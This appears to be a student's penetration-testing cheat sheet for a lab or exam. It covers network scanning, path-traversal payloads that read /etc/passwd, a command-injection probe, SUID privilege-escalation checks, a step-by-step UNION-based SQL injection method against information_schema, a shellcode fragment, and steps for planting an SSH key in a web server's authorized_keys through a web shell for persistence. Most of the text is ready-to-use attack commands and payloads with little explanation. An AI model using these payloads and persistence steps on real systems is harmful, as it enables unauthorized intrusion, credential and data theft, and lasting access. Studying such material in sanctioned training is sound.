```
IP: 10.50.24.178
================================================================================================
Host discovery
for i in {1..254};do (ping -c 1 192.168.28.$i 2>/dev/null | grep "bytes from" &);done

Port discovery
nmap -Pn -sT -T4 10.50.24.178 -p80,8080,22,4444,2222,4242,9999,3389
nmap -v -sT -Pn -T4 --script discovery <ip>

Banner grab
nc <ip> <port>

Web recon
nikto -h <ip>
nmap -Pn -T4 <ip> -p80 --script http-enum.nse

Directory traversal
../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../../etc/hosts
if "; whoami" does not work it has no command injection

rot13 or base64

login enter bash

whoami and hostname

sudo -l

suid/sgid
https://gtfobins.github.io/gtfobins/find/
find / -type f -perm /6000 -ls 2>/dev/null

if "which gdb" successull priv escalation will be buffer overflow. if not it will be gtfobins

ping sweep
for i in {1..254}; do (ping -c 192.168.28.$i | grep "bytes from" &); done

================================================================================================
<next ip>
================================================================================================
proxychains nmap -Pn -sT -T4 10.50.24.178 -p80,8080,22,4444,2222,4242,9999,3389

banner grab

SQL
0 Identify SQL Database (NOT LOGIN)
1 Identify method for SQL Database Variables
  1.1 Integers? Strings? Variable Names? Get? Post?
2 Identify vulnerable field
  2.1 You will try EVERY field
3 Identify number of Columns <- Skip and Parish
  3.1 UNION SELECT 1,2,3,4
  3.2 Verify placement of columns
4 Golden Statement
  4.1 UNION SELECT table_schema,table_name,column_name FROM information_schema.columns; #
  4.2 Ensure golden statement lines up with step 3 (padding,formatting)
5 Use Golden Statement to create custom queries
6 ????
7 Profit, pass the exam, leave COSC forever

if './' in gtfobin get rid of it

sudo proxychains nmap -Pn -sT -T4 <ip> -p 3389,9999,445,135,22

Shellcode
"\xa0\x12\x50\x62"

may find links in page source
================================================================================================
Key upload 
================================================================================================
ssh-keygen -t rsa
cat ~/.ssh/id_rsa.pub
copy
whoami in web shell find home directory
mkdir /var/www/.ssh
echo "<key>" >> /var/www/.ssh/authorized_keys
ssh
================================================================================================
Windows
================================================================================================
description-less service
rename
drag into correct place

auditpol /get /category:* | findstr /i "success failure"



```